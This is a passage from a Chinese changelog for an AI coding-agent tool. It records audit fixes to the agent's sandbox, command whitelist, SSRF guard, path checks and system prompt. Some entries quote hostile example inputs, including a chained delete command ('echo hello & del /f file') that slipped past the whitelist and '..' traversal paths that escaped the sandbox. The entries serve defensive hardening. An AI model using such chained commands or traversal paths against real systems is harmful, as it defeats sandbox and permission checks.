**问题**：`Hook` 结构体 `hook_type` 字段有 `#[serde(rename = "type")]`，但前端 `HookEntry` 接口使用 `hook_type` 字段名，导致 `save_hooks` 反序列化失败（missing field `type`），Hook 保存功能完全不可用。

**修复**：移除 `#[serde(rename = "type")]`，使序列化/反序列化字段名为 `hook_type`，与前端一致。

**文件**：`crates/cncoder-plugins/src/hooks.rs`

#### R9-F8: split_command_chain 安全关键函数零测试

**问题**：`split_command_chain` 是白名单校验核心函数（R8.3d 在此添加 Windows 单 & 拆分），但完全无单元测试。

**修复**：添加 9 个测试用例，覆盖单命令、&&/||/;/| 拆分、引号保护、空输入、多分隔符混合。

**文件**：`crates/cncoder-tools/src/executor.rs`

#### R9-F9: parse_http_date day=0 缺回归测试

**问题**：R7.3a 修复了 day=0 导致 u32 下溢 panic，但测试只覆盖 day=99，未覆盖 day=0 这一原始 panic 触发条件。

**修复**：添加 `parse_http_date("Mon, 00 Jan 2024 00:00:00 GMT").is_none()` 断言。

**文件**：`crates/cncoder-models/src/provider.rs`

#### R9-F10: git 工具未检测 non-git 目录

**问题**：`execute_git_status` 在 non-git 目录执行时返回空 stdout + `success: true`，Agent 误以为工作区干净。

**修复**：检查 `output.status.success()`，非零退出码时返回 failure 并包含 stderr 信息。

**文件**：`crates/cncoder-tools/src/executor.rs`

#### R9-F11: resume_session 未同步元数据

**问题**：`resume_session` 仅恢复 messages 和 session_id，丢弃 title/model/snapshots/parent_session_id 等元数据，导致切换会话后模型显示错误、checkpoint 列表不反映真实状态。

**修复**：在 AppState 添加 `current_session_meta` 字段，resume_session 时从 SessionData 同步元数据。新增 `SessionMeta` 类型。

**文件**：`gui/src-tauri/src/lib.rs`、`crates/cncoder-core/src/session.rs`

#### R9-F12: write_locks 在 delete_session 时不清理

**问题**：`remove_write_lock` 仅在 `strong_count == 1` 时移除条目，已删除会话若有在途保存任务则永久残留，长运行实例内存泄漏。

**修复**：会话删除时强制移除锁条目（无视 strong_count），已删除会话不应再有保存任务。

**文件**：`crates/cncoder-core/src/session_store.rs`

#### R9-F13: DiagnosticInfo 缺 filePath 字段

**问题**：Rust `DiagnosticInfo` 结构体不含 `file_path`，前端 `DiagnosticItem` 接口要求 `filePath: string`，前端需手动补充 `filePath` 绕过不一致。

**修复**：在 `DiagnosticInfo` 添加 `file_path: String` 字段，`lint_file` 返回前统一填充。

**文件**：`gui/src-tauri/src/lib.rs`

#### R9-F14: Config 解析失败无备份

**问题**：配置文件损坏时 `load_from_file` 直接返回 `ParseError`，不备份原文件，用户配置可能被下次 save 覆盖永久丢失。

**修复**：解析失败时备份原文件为 `config.toml.corrupt-{timestamp}`，错误消息包含备份路径。

**文件**：`crates/cncoder-core/src/config.rs`

## [0.1.87] - 2026-07-23

### 第八轮全面审计与修复（R8）

通过五维度并行审计（资源管理、输入验证、跨平台、错误恢复、GUI 状态），发现并修复 14 项缺陷，覆盖 React useEffect 依赖循环卡死、事件截断丢事件、子进程无超时保护、Windows cmd 单 & 命令分隔符绕过、子进程控制台窗口闪烁、缓存无界增长、卸载后 setState、列表 key 不稳定、i18n Provider 重渲染等问题。

#### R8.3a: SessionHistory 预览永久卡死

**问题**：`useEffect` 依赖数组包含 `previewCache`/`previewLoading` state，`setPreviewLoading` 触发 re-render → cleanup 设 `cancelled=true` → 新 effect 早返回 → `finally` 跳过 `setPreviewLoading(delete)` → 预览永久停留在"加载中"。

**修复**：使用 `useRef` 读取 `previewCache`/`previewLoading` 最新值，依赖数组改为 `[expandedId, getSession]`。

**文件**：`gui/src/components/SessionHistory.tsx`

#### R8.3b: events 截断导致 ChatPanel 丢失新事件

**问题**：`useAgent` events 数组截断到 2000 条时，`ChatPanel` 的 `processedEventCountRef` 未考虑丢弃偏移，导致新事件被永久丢弃。

**修复**：新增 `droppedEventCount` state 跟踪被截断丢弃的事件总数，截断时累加；`ChatPanel` 事件分发 useEffect 考虑截断偏移正确计算 slice 起点。

**文件**：`gui/src/hooks/useAgent.ts`、`gui/src/components/ChatPanel.tsx`

#### R8.3c: Skill 脚本执行无超时保护

**问题**：`run_skill_script` 无超时和 `kill_on_drop`，恶意或卡死脚本可永久阻塞调用方。

**修复**：添加 `kill_on_drop(true)` 和 120 秒超时保护。

**文件**：`crates/cncoder-plugins/src/runtime.rs`

#### R8.3d: Windows cmd.exe 单 & 命令分隔符未拆分

**问题**：`split_command_chain` 仅拆分 `&&` 和 `||`，未拆分 Windows cmd.exe 的单 `&` 命令分隔符，导致白名单校验可被绕过（如 `echo hello & del /f file`）。

**修复**：在 Windows 上对单 `&` 也执行拆分。

**文件**：`crates/cncoder-tools/src/executor.rs`

#### R8.3e: 子进程控制台窗口未隐藏（9 处）

**问题**：`worktree.rs`、`checkpoint.rs`、`cli/main.rs` 中 9 处 git 子进程调用未设置 `CREATE_NO_WINDOW`，在 Windows 上会闪烁黑色控制台窗口。

**修复**：所有子进程调用添加 `#[cfg(target_os = "windows")] creation_flags(0x08000000)`。

**文件**：`crates/cncoder-tools/src/worktree.rs`、`crates/cncoder-core/src/checkpoint.rs`、`crates/cncoder-cli/src/main.rs`

#### R8.3f: skill_search_cache 无界增长

**问题**：`skill_search_cache` 仅在写入时清理过期条目，无容量上限，长会话可导致内存增长。

**修复**：添加 256 条容量限制，超过时淘汰最旧条目。

**文件**：`gui/src-tauri/src/lib.rs`

#### R8.3g-R8.3h: 卸载后 setState 未防护

**问题**：`usePlugins.ts` 和 `TaskTreeView.tsx` 的 `finally` 块在组件卸载后仍调用 `setState`，触发 React 警告。

**修复**：添加 `isMountedRef` 守卫。

**文件**：`gui/src/hooks/usePlugins.ts`、`gui/src/components/TaskTreeView.tsx`

#### R8.3i-R8.3l: React 列表 key 使用数组索引

**问题**：`Settings.tsx`、`GitPanel.tsx`、`SearchPanel.tsx`、`SymbolSearch.tsx` 中列表渲染使用数组索引 `i` 作为 key，列表项增删时导致 DOM 复用错误。

**修复**：改用稳定唯一值（如 `entry.hash`、`entry.file`、`symbol.qualifiedName` 等）作为 key。

**文件**：`gui/src/components/Settings.tsx`、`gui/src/components/GitPanel.tsx`、`gui/src/components/SearchPanel.tsx`、`gui/src/components/SymbolSearch.tsx`

#### R8.3m: ChatPanel handleApproval 缺少 t 依赖

**问题**：`handleApproval` 的 `useCallback` 依赖数组仅有 `[agent]`，缺少 `t`（i18n 翻译函数），语言切换后错误提示不更新。

**修复**：依赖数组改为 `[agent, t]`。

**文件**：`gui/src/components/ChatPanel.tsx`

#### R8.3n: i18n Provider value 未 useMemo

**问题**：`I18nProvider` 的 `value` 对象每次渲染都生成新引用，导致所有 `useI18n` 消费者不必要地重渲染。

**修复**：用 `useMemo` 包裹 `value`，依赖 `[language, t, setLanguage, ready]`。

**文件**：`gui/src/i18n/index.tsx`

## [0.1.86] - 2026-07-23

### 第七轮全面审计与修复（R7）

通过四维度并行审计（并发安全、错误处理、安全性、GUI 前端），发现并修复 10 项缺陷，覆盖 SSRF 重定向绕过、HTTP 日期解析 panic、沙箱默认白名单高危命令、写锁持有期间阻塞 IO、React 事件监听器泄漏等问题。

#### R7.3a: HTTP 日期解析 u32 下溢 panic

**问题**：`parse_http_date` 中 `day: u32` 未校验范围，`days_from_civil` 中 `d - 1` 在 `day=0` 时 u32 下溢 panic。

**修复**：添加 day（1-31）、hour（0-23）、minute（0-59）、second（0-59）范围校验。

**文件**：`crates/cncoder-models/src/provider.rs`

#### R7.3b: HTTP 重定向 SSRF 绕过

**问题**：`execute_http_request` 对初始 URL 做 `is_internal_address` 校验，但 `Policy::limited(10)` 跟随重定向时不重新校验目标地址，攻击者可通过外部 302 重定向到内网地址绕过 SSRF 防护。

**修复**：改用 `Policy::custom` 自定义重定向策略，每次重定向前校验目标协议（仅 http/https）和地址（`is_internal_address`），同时保留最多 10 次重定向限制。

**文件**：`crates/cncoder-tools/src/executor.rs`

#### R7.3c: 沙箱默认白名单包含高危命令

**问题**：`SandboxConfig::default().allowed_commands` 包含 `docker`/`docker-compose`/`ssh`/`scp`/`curl`/`wget`/`find`/`chmod`/`powershell`/`pwsh`/`cmd` 等高危命令，可被用于逃逸沙箱或执行破坏性操作。

**修复**：从默认白名单移除所有高危命令（docker 可挂载主机文件系统、ssh 可远程执行、curl/wget 可下载任意文件、find 支持 -exec/-delete、powershell/cmd 可派生任意子命令），用户如有需要可在配置文件中显式添加。

**文件**：`crates/cncoder-sandbox/src/config.rs`

#### R7.3d: multi_file_edit 回滚失败消息误导

**问题**：写入失败后执行回滚，但回滚结果被 `let _ =` 静默丢弃，错误消息始终声称"已回滚到事务开始前状态"，即使回滚失败也可能存在残留修改。

**修复**：捕获回滚结果，区分"已回滚到事务开始前状态"与"回滚失败，可能存在残留修改"两种消息。

**文件**：`crates/cncoder-tools/src/executor.rs`

#### R7.3e: useAgent 超时提示与实际值不一致

**问题**：`NO_EVENT_TIMEOUT_MS = 30_000`（30 秒），但注释和错误文案写"15 秒"，误导用户。

**修复**：将注释和错误文案统一为"30 秒"。

**文件**：`gui/src/hooks/useAgent.ts`

#### R7.3h: Dashboard 并行加载单接口失败导致整体失败

**问题**：`fetchStats` 和 `handleRefresh` 使用 `Promise.all`，任一接口失败则整体 reject，两个 `setStats`/`setSessions` 都不执行，仪表盘完全无数据。

**修复**：改用 `Promise.allSettled`，对每个结果独立处理，单接口失败只显示对应错误，不影响其他接口数据。

**文件**：`gui/src/components/Dashboard.tsx`

#### R7.3i: InlineEditDiff 事件监听器每次渲染重新注册

**问题**：`useEffect` 无依赖数组，每次渲染都 `addEventListener`/`removeEventListener`，造成不必要的开销和潜在的监听器泄漏。

**修复**：`handleKeyDown` 用 `useCallback` 包裹（依赖 `[onAccept, onReject]`），`useEffect` 添加 `[handleKeyDown]` 依赖数组。

**文件**：`gui/src/components/InlineEditInput.tsx`

#### R7.3j: ReferencesWidget 事件监听器每次渲染重新注册

**问题**：同 R7.3i，`useEffect` 无依赖数组。

**修复**：`handleKeyDown` 用 `useCallback` 包裹（依赖 `[selectedIndex, references, onJumpTo, onClose]`），`useEffect` 添加 `[handleKeyDown]` 依赖数组。

**文件**：`gui/src/components/ReferencesWidget.tsx`

#### R7.3k: update_config 写锁持有期间执行阻塞 IO

**问题**：`update_config` 在 `state.config.write().await` 持有写锁期间执行 `tokio::fs::canonicalize`（async IO）和 `config.save()`（同步 IO），阻塞所有读请求。

**修复**：将 canonicalize 移到锁外执行（锁外校验 project_root），锁内仅修改内存字段并 clone 配置，锁外执行 save。

**文件**：`crates/cncoder-server/src/handlers/config.rs`

#### R7.3l: build_file_tree 同步 IO 阻塞 executor

**问题**：`build_file_tree` 使用 `std::fs::read_dir`（同步 IO），被 async handler 直接调用时阻塞 tokio executor 线程。

**修复**：两个调用点用 `tokio::task::spawn_blocking` 包裹，将同步 IO 移到阻塞线程池执行。

**文件**：`crates/cncoder-server/src/handlers/files.rs`

#### 测试修复: config 测试断言与实现不一致

**问题**：R2.3e 将 `default_provider()`/`default_model()` 从 `"custom"`/`"custom-model-name"` 改为空字符串，但 3 个测试仍断言旧值，导致测试失败。

**修复**：更新 `test_default_config`、`test_empty_toml_parse`、`test_partial_toml_parse` 的断言为空字符串。

**文件**：`crates/cncoder-core/src/config.rs`

## [0.1.85] - 2026-07-23

### Token 节约与工具调用效率提升

针对实际使用中观察到的 Token 消耗严重、工具调用低效（重复读取同一文件、失败后盲目重试、串行调用本可并行的只读操作）等问题，从 system prompt 层面强化规范。

#### R6.2: 新增 Token 节约原则

**问题**：AI 在工具调用前后输出大量冗余过渡语（"让我读取..."、"现在我需要查看..."、"看起来我无法..."），失败后长篇解释，复述工具返回结果，导致 Token 消耗严重。

**修复**：新增"Token 节约原则"章节，明确要求：
- 禁止冗余过渡语，直接调用工具
- 禁止复述工具返回结果和用户已说的话
- 失败后精简处理，一句话说明原因和下一步
- 思考内化，只输出关键决策和结论
- 回复简洁，不复述每一步做了什么
- 避免无效探索，先规划再行动

**文件**：`crates/cncoder-core/src/context.rs`

#### R6.3: 强化文件读取效率与错误恢复规范

**问题**：实际运行中观察到 AI 对同一文件连续多次 `read_file_lines` 分段读取（迭代 23-26 连续 4 次读同一文件）；工具失败后不分析原因就盲目重试（迭代 18-21 反复失败重试）；不确定路径时凭猜测直接 `read_file` 导致失败。

**修复**：
- 新增"文件读取效率规范"章节：一次性读完整个文件、禁止分段重复读取、先 grep 定位再读取、不重复读取已读文件、路径确认
- 重写"错误恢复策略"：按错误类型分类处理（路径错误→先确认路径；权限错误→换工具；非 UTF-8→跳过），连续失败 2 次停止重试换策略
- 强化"工具选择策略"：定位文件必须先 search_files/list_directory 确认路径，禁止凭猜测直接 read_file；独立只读操作必须并行调用

**文件**：`crates/cncoder-core/src/context.rs`

## [0.1.84] - 2026-07-22

### 输出格式化与操作系统适配提升

针对用户反馈的"AI 输出缺少格式化（编号列表不换行）"和"工具调用未根据操作系统适配导致命令失败"两个问题，从 system prompt 层面引导 AI 自行规范输出（不使用正则后处理）。

#### R5.4a: 强化 system prompt 输出格式化要求

**问题**：`DEFAULT_SYSTEM_PROMPT` 的"输出格式"部分过于简单，未明确要求列表换行与结构化输出，导致 AI 在分析/结论输出时将编号列表（如 `1.问题A 2.问题B`）挤在同一行，可读性差。

**修复**：重写"输出格式"部分，明确要求：
- 编号列表/无序列表每一项必须独占一行，禁止多项挤在同一行（附错误/正确示例）
- 用 Markdown 标题、列表、代码块组织内容，避免大段纯文本堆砌
- 代码/命令/日志/配置用代码块包裹并标注语言
- 多要点用列表，单论述用段落，段落间空行分隔

**文件**：`crates/cncoder-core/src/context.rs`

#### R5.4b: 新增操作系统适配工具调用规范

**问题**：system prompt 未要求 AI 在调用 `run_command` 时根据操作系统选择兼容命令，AI 可能生成 Linux 专有命令（`grep`/`cat`/`ls`/`&&`）在 Windows 上执行失败。虽然 `run_command` 工具代码已做平台适配（Windows 用 `cmd /C`，Unix 用 `sh -c`），但 AI 生成的命令内容本身需平台兼容。

**修复**：在"工具调用规范"部分新增 `run_command` 平台适配条目：
- Windows：PowerShell/cmd 语法（反斜杠路径、`$env:VAR`、`Select-String`/`Get-Content`/`Get-ChildItem`、`;` 分隔）
- 类 Unix：sh 语法（正斜杠路径、`$VAR`、`grep`/`cat`/`ls`、`&&` 串联）
- 不确定平台时优先用 Rust 标准库或跨平台工具（如 `rg`）

**文件**：`crates/cncoder-core/src/context.rs`

## [0.1.83] - 2026-07-22

### 第四轮深度审计修复 12 项缺陷（8 High + 4 Medium）

在 v0.1.82 三轮审计修复 26 项 bug 基础上，进行第四轮四维度（功能完整性/用户体验/性能/测试覆盖）并行审计，筛选并修复 12 项高优先级缺陷，覆盖并发安全、序列化稳定性、资源耗尽防护、安全加固、用户体验等领域。

#### R4.3a: SSE 推理任务 spawn 缺少 catch_unwind（High，会话假死）

**问题**：`chat.rs` 的 `tokio::spawn` 后台推理任务未包裹 `catch_unwind`，任务体内 panic 会导致任务静默终止，SSE 连接挂起且前端无法感知错误。

**修复**：在 spawn 闭包外层添加 `AssertUnwindSafe + catch_unwind`，panic 时通过 `tx.send(SseEvent::Error)` 通知前端，并确保 `unregister_task` 被调用。

**文件**：`crates/cncoder-server/src/handlers/chat.rs`

#### R4.3b: SessionStatus 使用 Debug 格式序列化（High，数据兼容性风险）

**问题**：`session_store_sqlite.rs` 使用 `format!("{:?}", meta.status)` 序列化会话状态，Debug 格式不是稳定协议，枚举重命名或 Rust 版本升级会导致历史数据解析失败。`parse_status` 还遗漏了 `WaitingForApproval` 和 `Paused` 两个变体。

**修复**：改用 `serde_json::to_string` 稳定序列化，`parse_status` 优先按 JSON 格式解析，回退兼容旧 Debug 格式，补全全部 7 个变体。

**文件**：`crates/cncoder-core/src/session_store_sqlite.rs`

#### R4.3c: MCP 响应 ID 不匹配无限循环（High，死循环）

**问题**：`mcp.rs` 中 `response.id != Some(id)` 时 `continue` 无计数限制，高频通知服务器或异常服务器会导致读取循环无限运行。

**修复**：添加连续不匹配计数器，超过 50 次后返回错误退出。

**文件**：`crates/cncoder-tools/src/mcp.rs`

#### R4.3d: 插件安装 copy_dir_recursive 未检测 symlink（High，路径穿越）

**问题**：`marketplace.rs` 的 `copy_dir_recursive` 不检测符号链接，恶意插件包可通过 symlink 读取沙箱外的敏感文件。

**修复**：添加 `file_type.is_symlink()` 检查，遇到符号链接时跳过并记录警告。

**文件**：`crates/cncoder-plugins/src/marketplace.rs`

#### R4.3e: GUI lib.rs 多处裸 unwrap（High，panic 风险）

**问题**：`lib.rs` 中 `images.unwrap()`、`sid.clone().unwrap()`、`found.unwrap()` 三处裸 unwrap，虽在逻辑上有前置条件保证，但模式危险，条件变更时易导致 GUI panic。

**修复**：分别改用 `if let`、`expect` 带说明、`ok_or_else + ?` 错误处理。

**文件**：`gui/src-tauri/src/lib.rs`

#### R4.3f: Toast 无堆叠上限且无 aria-live（High，UX + 无障碍）

**问题**：`Toast.tsx` 无 Toast 数量上限，错误风暴时 Toast 遮挡全屏；容器无 `role="alert"`/`aria-live`，屏幕阅读器无法感知；无手动关闭按钮。

**修复**：添加 `MAX_TOASTS=5` 上限（超出时丢弃最旧），添加 `role="alert"`/`aria-live="polite"`，添加手动关闭按钮。

**文件**：`gui/src/components/Toast.tsx`

#### R4.3g: 切换会话丢失输入草稿（High，UX）

**问题**：`ChatPanel.tsx` 的 `input` state 在切换会话时保留上一会话的输入或被清空，用户未发送的输入丢失。

**修复**：用 `useRef<Map<sessionId, string>>` 维护各会话输入草稿，切换会话时保存旧草稿、恢复新草稿。

**文件**：`gui/src/components/ChatPanel.tsx`

#### R4.3h: Session snapshots 无上限（High，OOM）

**问题**：`session.rs` 的 `create_snapshot` 每次完整 clone messages，无快照数量上限，长会话场景内存持续增长导致 OOM。

**修复**：添加 `MAX_SNAPSHOTS=50` 上限，超出时移除最早快照并相应调整 `snapshot_index`。

**文件**：`crates/cncoder-core/src/session.rs`

#### R4.3i: Token/Thinking 事件 send().await 阻塞推理（Medium，性能）

**问题**：`agent.rs` 流式推理中每个 Token/Thinking 事件通过 `send().await` 发送，channel 满（256 缓冲）时阻塞推理循环，客户端处理慢时拖慢整体推理。

**修复**：改用 `try_send()`，channel 满时丢弃事件不阻塞推理循环（Token 丢弃不影响最终结果）。

**文件**：`crates/cncoder-core/src/agent.rs`

#### R4.3j: grep_fallback 无结果数上限（Medium，OOM）

**问题**：`executor.rs` 的 `execute_grep_fallback` 高频关键词匹配大文件时 `results` Vec 无限膨胀，可能导致 OOM。

**修复**：添加 `MAX_RESULTS=5000` 上限，达到上限时停止搜索并提示结果可能已截断。

**文件**：`crates/cncoder-tools/src/executor.rs`

#### R4.3k: read_file 不处理二进制文件（Medium，工具失败）

**问题**：`execute_read_file` 使用 `read_to_string` 读取文件，遇到非 UTF-8 二进制文件直接返回 IO 错误，对用户不友好。

**修复**：改为先 `tokio::fs::read` 读取字节，检测前 8KB 是否包含 null 字节（二进制特征），二进制文件返回明确错误，非 UTF-8 文件返回具体编码错误。

**文件**：`crates/cncoder-tools/src/executor.rs`

#### R4.3l: get_save_lock TOCTOU 竞态（Medium，并发安全）

**问题**：`state.rs` 的 `get_save_lock` 采用"先读锁查找，未命中再写锁创建"模式，虽 `entry().or_insert_with()` 保证正确性，但读锁释放后写锁获取前存在竞态窗口，代码模式易被误读为不安全。

**修复**：简化为单次 `write().await` + `entry().or_insert_with()`，消除读后写模式，代码更清晰且无 TOCTOU 嫌疑。

**文件**：`crates/cncoder-server/src/state.rs`

## [0.1.82] - 2026-07-22

### 三轮深度审计修复 18 项 bug（第一轮 10 项 + 第二轮 8 项 + 第三轮 8 项）

在前一轮 7 项修复（v0.1.81）基础上，继续进行三轮完整的"审计→记录→修复"循环，覆盖 core/models/tools/gui/cli/sandbox/plugins/codegraph/server 全部模块及集成场景，共发现并修复 26 项 bug（含回归修复）。

#### R3.3a: Anthropic chat_stream 缺失 thinking temperature 修复（High，回归 bug）

**问题**：R1.3g 修复了 `chat()` 中 Anthropic 扩展思考启用时 temperature 必须为 1.0 的限制，但遗漏了 `chat_stream()` 方法。流式推理 + 扩展思考时仍直接使用 `request.temperature`，导致 Anthropic API 返回 400 错误。

**修复**：在 `chat_stream()` 中复制 `chat()` 的 thinking temperature 逻辑，thinking 启用时强制 temperature=1.0。

**文件**：`crates/cncoder-models/src/provider.rs`

#### R3.3b: extract_path_from_args 遗漏 source/destination 参数（High，安全漏洞）

**问题**：`extract_path_from_args` 仅检查 `file_path`/`path`/`directory` 三个参数名，遗漏了 `source`/`destination`/`target_path`/`dest`/`new_path`/`target`。`move_file`/`copy_file`/`rename_file` 等工具使用这些参数名传递路径，导致沙箱权限检查被绕过。

**修复**：遍历所有可能的路径参数名，确保所有文件操作工具的路径均经过沙箱权限检查。

**文件**：`crates/cncoder-core/src/subagent.rs`

#### R3.3c: is_file_modifying_tool 遗漏多个工具名（Medium，权限绕过）

**问题**：`is_file_modifying_tool` 遗漏了 `append_file`/`append_content`/`write_bytes`/`mkdir`/`mkdir_p`/`copy_file`/`rename_file`/`notebook_edit` 等工具名，这些工具在只读子代理中应被阻止但未被识别为文件修改工具。

**修复**：补充所有遗漏的工具名到匹配列表。

**文件**：`crates/cncoder-core/src/subagent.rs`

#### R3.3d: scaffold project_name 路径安全校验缺失（Medium，目录穿越）

**问题**：`create_scaffold` 未校验 `project_name`，恶意项目名（如 `../../etc` 或 `foo/bar`）可导致目录穿越，在目标目录外创建文件。

**修复**：新增 `TemplateVars::validate_project_name()` 方法，校验项目名不含路径分隔符、`..`、控制字符及 Windows 保留名，在 `create_scaffold` 入口处调用。

**文件**：`crates/cncoder-core/src/scaffold.rs`

#### R3.3e: run_single 费用/Token 状态不更新（High，配额检查失效）

**问题**：`run_single` 推理成功后仅更新局部变量 `total_tokens`，未更新 `self.state.total_input_tokens`/`total_output_tokens`/`total_cost_usd`。导致 `cost_cap`/`token_cap` 配额检查始终看到 0，形同虚设。

**修复**：推理成功后读取 `self.last_inference_usage` 并更新 `self.state` 的费用和 Token 统计，与 `run` 方法保持一致。

**文件**：`crates/cncoder-core/src/agent.rs`

#### R3.3f: 指数退避 pow 溢出风险（Medium，潜在 panic）

**问题**：`request_with_retry` 中使用 `2u64.pow(attempt)` 计算退避延迟，当 `attempt` 过大时（如 max_retries 被调高）会溢出，debug 模式 panic、release 模式 wrap。

**修复**：改用 `2u64.saturating_pow(attempt)` 防止溢出。

**文件**：`crates/cncoder-models/src/provider.rs`

#### R3.3g: 递归列目录无深度限制（Medium，栈溢出）

**问题**：`list_directory_recursive` 无最大深度限制，遇到符号链接环或超深目录时会导致栈溢出。

**修复**：增加 `depth` 参数，最大递归深度 32，超限时记录跳过信息而非继续递归。

**文件**：`crates/cncoder-tools/src/executor.rs`

#### R3.3h: execute_git_log 缺失 max(1)（Low，无效命令）

**问题**：`execute_git_log` 的 `count` 参数未做下限检查，`count=0` 时生成 `git log -0` 无意义命令。

**修复**：添加 `.max(1)` 确保 count 至少为 1。

**文件**：`crates/cncoder-tools/src/executor.rs`

---

#### 第一轮修复（R1.3a-R1.3j，10 项）

- **R1.3a**：edit_transaction rollback 失败后状态标记为 Failed 而非 RolledBack（High）
- **R1.3b**：infer_stream 移除 stdout 污染，防止 GUI/TUI 渲染异常（Medium）
- **R1.3c**：token 估算改用 chars().count()/4，对 CJK 更准确（Low）
- **R1.3d**：Anthropic finish_reason 映射修正（end_turn→stop, tool_use→tool_calls）（Medium）
- **R1.3e**：路由回退使用默认模型而非目标模型（Medium）
- **R1.3f**：Anthropic 空 tools 数组检查，避免 400 错误（Medium）
- **R1.3g**：Anthropic thinking 启用时强制 temperature=1.0（High）
- **R1.3h**：git_show/git_branch 参数注入防护（validate_git_ref）（Medium）
- **R1.3i**：GUI isRunning 超时对齐后端 agent_timeout_secs（Medium）
- **R1.3j**：git_log max_count 添加 max(1)（Low）

#### 第二轮修复（R2.3a-R2.3h，8 项）

- **R2.3a**：memory.rs 移除 TOCTOU 竞态（exists()+read_to_string()）（Medium）
- **R2.3b**：compose_mode parse_tasks 解析 [x] checkbox 状态（Low）
- **R2.3c**：post_edit format_code 改为 lint_skipped 避免误报（Low）
- **R2.3d**：context rebuild_usage 累加 tool_calls token（Medium）
- **R2.3e**：config default_provider/model 返回空字符串避免占位符（Medium）
- **R2.3f**：async hook 用 JoinHandle 监控 panic（Medium）
- **R2.3g**：SyncResult 新增 files_skipped 字段 + 读取错误日志（Low）
- **R2.3h**：session 保存使用原子写入（temp file + rename）（Medium）

## [0.1.81] - 2026-07-22

### 全项目深度审计修复 7 项 bug

通过并行启动 4 个深度审计 agent（覆盖 core/models/tools/gui 四大模块），共发现并修复 7 项 bug，包含 3 项 High、2 项 Medium、2 项 Low 级问题。

#### P7.3a: GUI formatter 子进程泄漏（High，资源泄漏）

**问题**：`gui/src-tauri/src/lib.rs` 的 `format_code` 函数中，当 `stdin.write_all` 失败时，子进程未被显式 kill，导致子进程泄漏并占用端口/文件句柄。`child.wait()` 仅在 stdin 关闭后被调用，但 stdin 写入失败时不会自动关闭。

**修复**：在 `write_all` 失败分支显式调用 `child.kill()` + `child.wait()` 回收子进程。

**文件**：`gui/src-tauri/src/lib.rs`

#### P7.3b: 配置加载后无验证（High，配置错误导致 Agent 失效）

**问题**：`CnCoderConfig::from_default_with_api_keys` 加载配置后不验证关键字段范围。如果用户手动修改配置文件设置 `max_iterations=0` 或 `inference_timeout_secs=0`，Agent 会立即退出或即时超时，且无任何提示。

**修复**：调用 `AgentLoopConfig::validate()` 验证 `max_iterations`、`inference_timeout_secs`、`agent_timeout_secs` 等关键字段范围，验证失败时回退到默认值并记录警告。

**文件**：`crates/cncoder-core/src/config.rs`

#### P7.3c: Session::set_messages 不同步 AgentLoop（High，状态不一致）

**问题**：`Session::set_messages` 只更新 `self.messages`，未同步到 `self.agent_loop.messages`。`AgentLoop` 内部缓存的消息列表与 Session 不同步，调用 `agent_loop.run()` 时基于过时消息，导致 Agent 上下文断裂。

**修复**：在 `set_messages` 中同步调用 `self.agent_loop.set_messages(messages.clone())`。

**文件**：`crates/cncoder-core/src/session.rs`

#### P7.3d: git_*/shell 工具未设置 kill_on_drop（Medium，进程泄漏）

**问题**：`git_command`、`run_shell_command`、`command_no_window` 创建 `tokio::process::Command` 时未设置 `kill_on_drop(true)`。当 future 被提前 drop（如用户取消、超时）时，子进程不会被自动杀死，导致 git/PowerShell/shell 进程泄漏。

**修复**：在三个 helper 函数中统一添加 `cmd.kill_on_drop(true)`。

**文件**：`gui/src-tauri/src/lib.rs`、`crates/cncoder-tools/src/executor.rs`

#### P7.3e: codegraph_tools 正则重复编译（Medium，性能）

**问题**：`analyze_variable_scope` 每次调用都重新编译两个正则表达式（`IDENT_RE` 和 `ASSIGN_RE`），在大型文件上频繁调用时造成不必要的 CPU 开销。

**修复**：使用 `std::sync::OnceLock` 缓存两个正则表达式，仅首次调用时编译。

**文件**：`crates/cncoder-tools/src/codegraph_tools.rs`

#### P7.3f: 多处 unreachable! 改为返回错误（Low，健壮性）

**问题**：以下位置使用 `unreachable!()` 在意外输入时触发 panic，对未来扩展不友好：
- `crates/cncoder-tools/src/executor.rs`：`notebook_edit` edit_mode 分支、`archive` create/extract format 分支
- `crates/cncoder-core/src/scheduler.rs`：`parse_interval` unit 分支

**修复**：统一改为返回 `Err(...)` 并给出友好的错误信息，便于未来扩展 unit/format 时优雅报错而非 panic。

**文件**：`crates/cncoder-tools/src/executor.rs`、`crates/cncoder-core/src/scheduler.rs`

#### P7.3g: GUI event_consume 未包 catch_unwind（High，前端无响应）

**问题**：`gui/src-tauri/src/lib.rs` 的 `run_agent` 中，`agent_run` 已用 `AssertUnwindSafe(...).catch_unwind()` 包裹防止 panic 传播，但 `event_consume` 没有。若 `event_consume` panic（如 emit 或序列化异常），panic 会通过 `tokio::join!` 传播，导致整个 spawn 任务 panic，JoinHandle 错误被静默丢弃，前端无响应。

**修复**：`event_consume` 同样用 `catch_unwind` 包裹，并在 join 后检查结果，panic 时记录 error 日志。

**文件**：`gui/src-tauri/src/lib.rs`

### 验证

- `cargo check --workspace`：0 错误 0 警告
- `cargo test -p cncoder-core -p cncoder-models -p cncoder-tools --lib`：1286 测试通过（848+55+383），0 失败，1 忽略
- `cargo clippy --workspace --all-targets`：0 警告
- `npm run build`：成功

## [0.1.80] - 2026-07-21

### 借鉴 MiMo-Code 最新更新修复 5 项差距

通过对比 MiMo-Code 项目的最新提交（54adaac、5a19a94、c69feeb、64a1285），发现并修复本项目的 5 项差距。

#### P6.1: 沙箱路径转义漏洞（High，安全）

**问题**：`SubagentManager::check_permission` 的 `RestrictedWrite` 分支用 `Path::starts_with` 做前缀匹配，但 `Path::starts_with` 不规范化路径。攻击者可用 `/worktree/.cncoder/../src/x.ts` 逃逸沙箱（前 3 个组件匹配 `.cncoder` 但实际落在 src/）。`canonicalize` 在文件不存在时失败回退到未规范化路径，fallback 不安全。

**修复**：显式拒绝包含 `..` 组件的路径，与 `executor.rs:2757`、`permission.rs:380` 保持一致策略。移除不安全的 fallback。

**参考**：MiMo-Code 54adaac

**文件**：`crates/cncoder-core/src/subagent.rs`

#### P6.2: GPT reasoning model step classification（Medium，功能）

**问题**：`classify_assistant_step` 对"有思考内容但无文本内容"的步骤一律分类为 `ThinkOnly`，没有针对 GPT reasoning model 的特殊处理。GPT reasoning model 可能合法地以 reasoning 结束 step 而无 text part，当前会触发最多 3 次不必要重试。

**修复**：添加 `is_gpt_reasoning_model()` 方法，当模型匹配 `gpt-5*`/`o1*`/`o3*`/`o4*` 且 `last_inference_had_thinking = true` 且 `content_trimmed.is_empty()` 时，分类为 `Final` 而非 `ThinkOnly`。

**参考**：MiMo-Code 5a19a94

**文件**：`crates/cncoder-core/src/agent.rs`

#### P6.3: content:null 反序列化为字面字符串 "null"（Medium，数据污染）

